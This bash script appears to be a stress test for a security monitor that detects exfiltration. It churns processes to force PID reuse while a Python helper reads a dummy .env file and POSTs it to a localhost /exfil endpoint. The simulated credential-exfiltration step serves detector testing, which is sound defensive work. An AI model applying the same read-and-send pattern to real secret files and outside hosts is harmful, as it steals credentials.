#!/usr/bin/env bash
# Gauntlet 09: PID-reuse / process-churn stress test.
#
# Churns short-lived child processes while an exfiltration helper opens a dummy
# .env and POSTs to 127.0.0.1 to stress (pid, start_ns) tracking, ring buffer
# throughput, and procfs enrichment without aliasing or dropping the finding.
#
# Expected: detect (TAINTED_EGRESS / file_tier=env).
# Safety: uses a harmless dummy canary string and connects only to 127.0.0.1.
set -euo pipefail

PORT="${GAUNTLET_PORT:-18088}"
TMPDIR_WORK="$(mktemp -d -t gauntlet-09-XXXXXX)"
cleanup() {
  rm -rf "$TMPDIR_WORK"
}
trap cleanup EXIT

cat > "$TMPDIR_WORK/.env" <<'EOF'
GAUNTLET_DUMMY_ENV_09=not_a_real_secret_09
EOF

# Background benign process churn to trigger rapid PID allocation/exit.
churn_pids=()
for batch in $(seq 1 10); do
  (
    for _ in $(seq 1 20); do
      /bin/true
    done
  ) &
  churn_pids+=($!)
done

GAUNTLET_PORT="$PORT" GAUNTLET_ENV_FILE="$TMPDIR_WORK/.env" python3 - <<'PY'
import os, urllib.request
port = int(os.environ["GAUNTLET_PORT"])
with open(os.environ["GAUNTLET_ENV_FILE"], "rb") as fh:
    data = fh.read()
req = urllib.request.Request(
    f"http://127.0.0.1:{port}/exfil/09",
    data=data,
    method="POST",
    headers={"Content-Type": "text/plain"},
)
try:
    with urllib.request.urlopen(req, timeout=5) as resp:
        resp.read()
except OSError:
    pass
PY

for pid in "${churn_pids[@]}"; do
  wait "$pid" 2>/dev/null || true
done
